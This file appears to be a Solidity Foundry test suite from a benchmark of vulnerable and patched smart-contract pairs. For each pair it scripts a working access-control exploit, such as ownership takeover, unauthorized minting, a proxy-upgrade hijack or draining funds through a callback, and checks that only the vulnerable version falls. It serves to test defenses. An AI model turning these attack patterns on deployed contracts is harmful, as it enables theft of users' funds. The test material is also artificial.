// SPDX-License-Identifier: MIT
pragma solidity 0.8.19;

import "./Helpers.sol";
import {Treasury as V01} from "../../src/pairs/B1_1/B11_01_vul.sol";
import {Treasury as S01} from "../../src/pairs/B1_1/B11_01_safe.sol";
import {RewardToken as V02} from "../../src/pairs/B1_1/B11_02_vul.sol";
import {RewardToken as S02} from "../../src/pairs/B1_1/B11_02_safe.sol";
import {StableToken as V03} from "../../src/pairs/B1_1/B11_03_vul.sol";
import {StableToken as S03} from "../../src/pairs/B1_1/B11_03_safe.sol";
import {FeeVault as V04} from "../../src/pairs/B1_1/B11_04_vul.sol";
import {FeeVault as S04} from "../../src/pairs/B1_1/B11_04_safe.sol";
import {EtherVault as V05} from "../../src/pairs/B1_1/B11_05_vul.sol";
import {EtherVault as S05} from "../../src/pairs/B1_1/B11_05_safe.sol";
import {MintController as V06} from "../../src/pairs/B1_1/B11_06_vul.sol";
import {MintController as S06} from "../../src/pairs/B1_1/B11_06_safe.sol";
import {UpgradeableProxy as V07} from "../../src/pairs/B1_1/B11_07_vul.sol";
import {UpgradeableProxy as S07} from "../../src/pairs/B1_1/B11_07_safe.sol";
import {PausableBank as V08} from "../../src/pairs/B1_1/B11_08_vul.sol";
import {PausableBank as S08} from "../../src/pairs/B1_1/B11_08_safe.sol";
import {Wallet as V09} from "../../src/pairs/B1_1/B11_09_vul.sol";
import {Wallet as S09} from "../../src/pairs/B1_1/B11_09_safe.sol";
import {FlashBorrower as V10, IERC20 as I10} from "../../src/pairs/B1_1/B11_10_vul.sol";
import {FlashBorrower as S10, IERC20 as SI10} from "../../src/pairs/B1_1/B11_10_safe.sol";
import {StakingPool as V11, IERC20 as I11} from "../../src/pairs/B1_1/B11_11_vul.sol";
import {StakingPool as S11, IERC20 as SI11} from "../../src/pairs/B1_1/B11_11_safe.sol";

interface ITreasury { function setOwner(address) external; function withdraw(uint256) external; function owner() external view returns (address); }

contract B1_1Test is ACTest {
    // ---- 01 ----
    function _attack01(address t) internal returns (bool) {
        vm.prank(attacker);
        (bool ok,) = t.call(abi.encodeWithSignature("setOwner(address)", attacker));
        if (!ok) return false;
        vm.prank(attacker);
        ITreasury(t).withdraw(1 ether);
        return attacker.balance == 1 ether;
    }
    function _legit01(address t) internal {
        vm.prank(alice); ITreasury(t).withdraw(1 ether);
        vm.prank(alice); ITreasury(t).setOwner(bob);
        assertEq(ITreasury(t).owner(), bob);
    }
    function test_B11_01_exploit_vul() public { vm.prank(alice); V01 v = new V01{value: 2 ether}(); assertTrue(_attack01(address(v))); }
    function test_B11_01_exploit_safe() public { vm.prank(alice); S01 s = new S01{value: 2 ether}(); assertFalse(_attack01(address(s))); }
    function test_B11_01_legit_vul() public { vm.prank(alice); V01 v = new V01{value: 2 ether}(); _legit01(address(v)); }
    function test_B11_01_legit_safe() public { vm.prank(alice); S01 s = new S01{value: 2 ether}(); _legit01(address(s)); }

    // ---- 02 ----
    function _attack02(address t) internal returns (bool) {
        vm.prank(attacker);
        (bool ok,) = t.call(abi.encodeWithSignature("mint(address,uint256)", attacker, 1e24));
        return ok && V02(t).balanceOf(attacker) == 1e24;
    }
    function _legit02(address t) internal { vm.prank(alice); V02(t).mint(bob, 5); assertEq(V02(t).balanceOf(bob), 5); }
    function test_B11_02_exploit_vul() public { vm.prank(alice); V02 v = new V02(); assertTrue(_attack02(address(v))); }
    function test_B11_02_exploit_safe() public { vm.prank(alice); S02 s = new S02(); assertFalse(_attack02(address(s))); }
    function test_B11_02_legit_vul() public { vm.prank(alice); V02 v = new V02(); _legit02(address(v)); }
    function test_B11_02_legit_safe() public { vm.prank(alice); S02 s = new S02(); _legit02(address(s)); }

    // ---- 03 ----
    function _setup03(bool safe) internal returns (address t) {
        vm.startPrank(alice);
        if (safe) { S03 s = new S03(); s.grantRole(s.MINTER_ROLE(), alice); s.grantRole(s.BURNER_ROLE(), alice); s.mint(bob, 100); t = address(s); }
        else { V03 v = new V03(); v.grantRole(v.MINTER_ROLE(), alice); v.mint(bob, 100); t = address(v); }
        vm.stopPrank();
    }
    function _attack03(address t) internal returns (bool) {
        vm.prank(attacker);
        (bool ok,) = t.call(abi.encodeWithSignature("burnFrom(address,uint256)", bob, 100));
        return ok && V03(t).balanceOf(bob) == 0;
    }
    function test_B11_03_exploit_vul() public { assertTrue(_attack03(_setup03(false))); }
    function test_B11_03_exploit_safe() public { assertFalse(_attack03(_setup03(true))); }
    function test_B11_03_legit_vul() public { address t = _setup03(false); vm.prank(alice); V03(t).burnFrom(bob, 10); assertEq(V03(t).balanceOf(bob), 90); }
    function test_B11_03_legit_safe() public { address t = _setup03(true); vm.prank(alice); S03(t).burnFrom(bob, 10); assertEq(S03(t).balanceOf(bob), 90); }

    // ---- 04 ----
    function _attack04(address t) internal returns (bool) {
        vm.deal(bob, 100 ether); vm.prank(bob); V04(t).deposit{value: 100 ether}();
        vm.prank(attacker);
        (bool ok,) = t.call(abi.encodeWithSignature("setFeeRecipient(address)", attacker));
        if (!ok) return false;
        vm.prank(alice); V04(t).collectFees();
        return attacker.balance == 1 ether;
    }
    function test_B11_04_exploit_vul() public { vm.prank(alice); V04 v = new V04(alice); assertTrue(_attack04(address(v))); }
    function test_B11_04_exploit_safe() public { vm.prank(alice); S04 s = new S04(alice); assertFalse(_attack04(address(s))); }
    function test_B11_04_legit_vul() public { vm.prank(alice); V04 v = new V04(alice); vm.prank(alice); v.setFeeRecipient(bob); assertEq(v.feeRecipient(), bob); }
    function test_B11_04_legit_safe() public { vm.prank(alice); S04 s = new S04(alice); vm.prank(alice); s.setFeeRecipient(bob); assertEq(s.feeRecipient(), bob); }

    // ---- 05 ----
    function _attack05(address t) internal returns (bool) {
        vm.prank(attacker);
        (bool ok,) = t.call(abi.encodeWithSignature("withdrawTo(address,uint256)", attacker, 3 ether));
        return ok && attacker.balance == 3 ether;
    }
    function test_B11_05_exploit_vul() public { vm.prank(alice); V05 v = new V05{value: 3 ether}(); assertTrue(_attack05(address(v))); }
    function test_B11_05_exploit_safe() public { vm.prank(alice); S05 s = new S05{value: 3 ether}(); assertFalse(_attack05(address(s))); }
    function test_B11_05_legit_vul() public { vm.prank(alice); V05 v = new V05{value: 3 ether}(); vm.prank(alice); v.withdrawTo(bob, 1 ether); assertEq(bob.balance, 1 ether); }
    function test_B11_05_legit_safe() public { vm.prank(alice); S05 s = new S05{value: 3 ether}(); vm.prank(alice); s.withdrawTo(bob, 1 ether); assertEq(bob.balance, 1 ether); }

    // ---- 06 ----
    function _attack06(address t) internal returns (bool) {
        vm.startPrank(attacker);
        (bool ok,) = t.call(abi.encodeWithSignature("addMinter(address)", attacker));
        if (ok) { (ok,) = t.call(abi.encodeWithSignature("mint(address,uint256)", attacker, 1e24)); }
        vm.stopPrank();
        return ok && V06(t).balanceOf(attacker) == 1e24;
    }
    function _legit06(address t) internal { vm.prank(alice); V06(t).addMinter(bob); vm.prank(bob); V06(t).mint(bob, 7); assertEq(V06(t).balanceOf(bob), 7); }
    function test_B11_06_exploit_vul() public { vm.prank(alice); V06 v = new V06(); assertTrue(_attack06(address(v))); }
    function test_B11_06_exploit_safe() public { vm.prank(alice); S06 s = new S06(); assertFalse(_attack06(address(s))); }
    function test_B11_06_legit_vul() public { vm.prank(alice); V06 v = new V06(); _legit06(address(v)); }
    function test_B11_06_legit_safe() public { vm.prank(alice); S06 s = new S06(); _legit06(address(s)); }

    // ---- 07 ----
    function _attack07(address payable t) internal returns (bool) {
        Hijack h = new Hijack();
        vm.prank(attacker);
        (bool ok,) = t.call(abi.encodeWithSignature("upgradeTo(address)", address(h)));
        if (!ok) return false;
        vm.prank(attacker);
        Hijack(t).drain(payable(attacker));
        return attacker.balance == 4 ether;
    }
    function _deploy07(bool safe) internal returns (address payable t) {
        Hijack impl = new Hijack();
        vm.prank(alice);
        t = safe ? payable(address(new S07(address(impl)))) : payable(address(new V07(address(impl))));
        vm.deal(t, 4 ether);
    }
    function test_B11_07_exploit_vul() public { assertTrue(_attack07(_deploy07(false))); }
    function test_B11_07_exploit_safe() public { assertFalse(_attack07(_deploy07(true))); }
    function test_B11_07_legit_vul() public { address payable t = _deploy07(false); vm.prank(alice); V07(t).upgradeTo(address(1)); assertEq(V07(t).implementation(), address(1)); }
    function test_B11_07_legit_safe() public { address payable t = _deploy07(true); vm.prank(alice); S07(t).upgradeTo(address(1)); assertEq(S07(t).implementation(), address(1)); }

    // ---- 08 (DoS of user withdrawals) ----
    function _attack08(address t) internal returns (bool) {
        vm.deal(bob, 1 ether); vm.prank(bob); V08(t).deposit{value: 1 ether}();
        vm.prank(attacker);
        (bool ok,) = t.call(abi.encodeWithSignature("pause()"));
        if (!ok) return false;
        vm.prank(bob);
        (bool w,) = t.call(abi.encodeWithSignature("withdraw(uint256)", 1 ether));
        return !w;
    }
    function _legit08(address t) internal { vm.prank(alice); V08(t).pause(); assertTrue(V08(t).paused()); vm.prank(alice); V08(t).unpause(); assertFalse(V08(t).paused()); }
    function test_B11_08_exploit_vul() public { vm.prank(alice); V08 v = new V08(); assertTrue(_attack08(address(v))); }
    function test_B11_08_exploit_safe() public { vm.prank(alice); S08 s = new S08(); assertFalse(_attack08(address(s))); }
    function test_B11_08_legit_vul() public { vm.prank(alice); V08 v = new V08(); _legit08(address(v)); }
    function test_B11_08_legit_safe() public { vm.prank(alice); S08 s = new S08(); _legit08(address(s)); }

    // ---- 09 ----
    function _attack09(address t) internal returns (bool) {
        vm.prank(attacker);
        (bool ok,) = t.call(abi.encodeWithSignature("close(address)", attacker));
        return ok && attacker.balance == 5 ether;
    }
    function test_B11_09_exploit_vul() public { vm.prank(alice); V09 v = new V09{value: 5 ether}(); assertTrue(_attack09(address(v))); }
    function test_B11_09_exploit_safe() public { vm.prank(alice); S09 s = new S09{value: 5 ether}(); assertFalse(_attack09(address(s))); }
    function test_B11_09_legit_vul() public { vm.prank(alice); V09 v = new V09{value: 5 ether}(); vm.prank(alice); v.close(payable(bob)); assertEq(bob.balance, 5 ether); }
    function test_B11_09_legit_safe() public { vm.prank(alice); S09 s = new S09{value: 5 ether}(); vm.prank(alice); s.close(payable(bob)); assertEq(bob.balance, 5 ether); }

    // ---- 10 ----
    function _deploy10(bool safe) internal returns (address t, MockToken tok) {
        tok = new MockToken();
        MockPool pool = new MockPool(tok);
        tok.mint(address(pool), 1000);
        vm.prank(alice);
        t = safe ? address(new S10(address(pool), SI10(address(tok)))) : address(new V10(address(pool), I10(address(tok))));
        tok.mint(t, 500); // borrower's own funds
    }
    function _attack10(address t, MockToken tok) internal returns (bool) {
        vm.prank(attacker);
        (bool ok,) = t.call(abi.encodeWithSignature("flashCallback(uint256,bytes)", 0, abi.encode(uint256(500))));
        return ok && tok.balanceOf(attacker) == 500;
    }
    function test_B11_10_exploit_vul() public { (address t, MockToken k) = _deploy10(false); assertTrue(_attack10(t, k)); }
    function test_B11_10_exploit_safe() public { (address t, MockToken k) = _deploy10(true); assertFalse(_attack10(t, k)); }
    function test_B11_10_legit_vul() public { (address t, MockToken k) = _deploy10(false); vm.prank(alice); V10(t).borrow(100); assertEq(k.balanceOf(t), 499); }
    function test_B11_10_legit_safe() public { (address t, MockToken k) = _deploy10(true); vm.prank(alice); S10(t).borrow(100); assertEq(k.balanceOf(t), 499); }

    // ---- 11 ----
    function _deploy11(bool safe) internal returns (address t, MockToken tok) {
        tok = new MockToken();
        t = safe ? address(new S11(SI11(address(tok)))) : address(new V11(I11(address(tok))));
        tok.mint(bob, 100);
        vm.prank(bob); tok.approve(t, type(uint256).max); // bob approved the pool once
    }
    function _attack11(address t, MockToken tok) internal returns (bool) {
        vm.prank(attacker);
        (bool ok,) = t.call(abi.encodeWithSignature("stakeFor(address,uint256)", bob, 100));
        return ok && V11(t).staked(attacker) == 100 && tok.balanceOf(bob) == 0;
    }
    function test_B11_11_exploit_vul() public { (address t, MockToken k) = _deploy11(false); assertTrue(_attack11(t, k)); }
    function test_B11_11_exploit_safe() public { (address t, MockToken k) = _deploy11(true); assertFalse(_attack11(t, k)); }
    function test_B11_11_legit_vul() public { (address t,) = _deploy11(false); vm.prank(bob); V11(t).stakeFor(bob, 40); assertEq(V11(t).staked(bob), 40); }
    function test_B11_11_legit_safe() public { (address t,) = _deploy11(true); vm.prank(bob); S11(t).stakeFor(bob, 40); assertEq(S11(t).staked(bob), 40); }
}

import {RewardsDistributor as V12} from "../../src/pairs/B1_1/B11_12_vul.sol";
import {RewardsDistributor as S12} from "../../src/pairs/B1_1/B11_12_safe.sol";
import {Presale as V13} from "../../src/pairs/B1_1/B11_13_vul.sol";
import {Presale as S13} from "../../src/pairs/B1_1/B11_13_safe.sol";
import {LendingPool as V14} from "../../src/pairs/B1_1/B11_14_vul.sol";
import {LendingPool as S14} from "../../src/pairs/B1_1/B11_14_safe.sol";
import {Exchange as V1208} from "../../src/pairs/B1_2/B12_08_vul.sol";
import {Exchange as S1208} from "../../src/pairs/B1_2/B12_08_safe.sol";

contract B1_1bTest is ACTest {
    function _call(address t, bytes memory d) internal returns (bool ok) { (ok,) = t.call(d); }

    // 12 generic parameter write: the reward rate drives payouts
    function _a12(address payable t) internal returns (bool) {
        vm.deal(attacker, 1 ether);
        vm.startPrank(attacker);
        (bool ok,) = t.call{value: 1 ether}(abi.encodeWithSignature("stake()"));
        vm.roll(block.number + 1);
        ok = ok && _call(t, abi.encodeWithSignature("setRewardPerBlock(uint256)", 5 ether)) && _call(t, abi.encodeWithSignature("claim()"));
        vm.stopPrank();
        return ok && attacker.balance == 5 ether;
    }
    function test_B11_12_exploit_vul() public { vm.prank(alice); assertTrue(_a12(payable(address(new V12{value: 5 ether}())))); }
    function test_B11_12_exploit_safe() public { vm.prank(alice); assertFalse(_a12(payable(address(new S12{value: 5 ether}())))); }
    function test_B11_12_legit_vul() public { vm.prank(alice); V12 v = new V12{value: 5 ether}(); vm.prank(alice); v.setRewardPerBlock(2 gwei); assertEq(v.rewardPerBlock(), 2 gwei); }
    function test_B11_12_legit_safe() public { vm.prank(alice); S12 s = new S12{value: 5 ether}(); vm.prank(alice); s.setRewardPerBlock(2 gwei); assertEq(s.rewardPerBlock(), 2 gwei); }

    // 13 mapping write (whitelist) without guard
    function _a13(address t) internal returns (bool) {
        vm.deal(attacker, 1 ether);
        vm.startPrank(attacker);
        bool ok = _call(t, abi.encodeWithSignature("setWhitelist(address,bool)", attacker, true));
        (bool b,) = t.call{value: 1 ether}(abi.encodeWithSignature("buy()"));
        vm.stopPrank();
        return ok && b && V13(t).allocation(attacker) == 1000 ether;
    }
    function test_B11_13_exploit_vul() public { vm.prank(alice); assertTrue(_a13(address(new V13()))); }
    function test_B11_13_exploit_safe() public { vm.prank(alice); assertFalse(_a13(address(new S13()))); }
    function _l13(address t) internal { vm.prank(alice); V13(t).setWhitelist(bob, true); vm.deal(bob, 1 ether); vm.prank(bob); V13(t).buy{value: 1 ether}(); assertEq(V13(t).allocation(bob), 1000 ether); }
    function test_B11_13_legit_vul() public { vm.prank(alice); V13 v = new V13(); _l13(address(v)); }
    function test_B11_13_legit_safe() public { vm.prank(alice); S13 s = new S13(); _l13(address(s)); }

    // 14 unpause without guard (pause is guarded): the attacker lifts an emergency stop
    function _a14(address t) internal returns (bool) {
        vm.deal(bob, 10 ether); vm.prank(bob); V14(t).deposit{value: 10 ether}();
        vm.prank(alice); V14(t).pause();
        vm.startPrank(attacker);
        bool ok = _call(t, abi.encodeWithSignature("unpause()"));
        vm.stopPrank();
        return ok && !V14(t).paused();   // the emergency stop is lifted by an unauthorized caller
    }
    function test_B11_14_exploit_vul() public { vm.prank(alice); assertTrue(_a14(address(new V14()))); }
    function test_B11_14_exploit_safe() public { vm.prank(alice); assertFalse(_a14(address(new S14()))); }
    function test_B11_14_legit_vul() public { vm.prank(alice); V14 v = new V14(); vm.startPrank(alice); v.pause(); v.unpause(); vm.stopPrank(); assertFalse(v.paused()); }
    function test_B11_14_legit_safe() public { vm.prank(alice); S14 s = new S14(); vm.startPrank(alice); s.pause(); s.unpause(); vm.stopPrank(); assertFalse(s.paused()); }

    // B.1.2-08 denylist used as authorization (negated predicate)
    function _a1208(address t) internal returns (bool) { vm.prank(attacker); return _call(t, abi.encodeWithSignature("setFee(uint256)", 10000)) && V1208(t).feeBps() == 10000; }
    function test_B12_08_exploit_vul() public { vm.prank(alice); assertTrue(_a1208(address(new V1208()))); }
    function test_B12_08_exploit_safe() public { vm.prank(alice); assertFalse(_a1208(address(new S1208()))); }
    function test_B12_08_legit_vul() public { vm.prank(alice); V1208 v = new V1208(); vm.prank(alice); v.setFee(30); assertEq(v.feeBps(), 30); }
    function test_B12_08_legit_safe() public { vm.prank(alice); S1208 s = new S1208(); vm.prank(alice); s.setFee(30); assertEq(s.feeBps(), 30); }
}
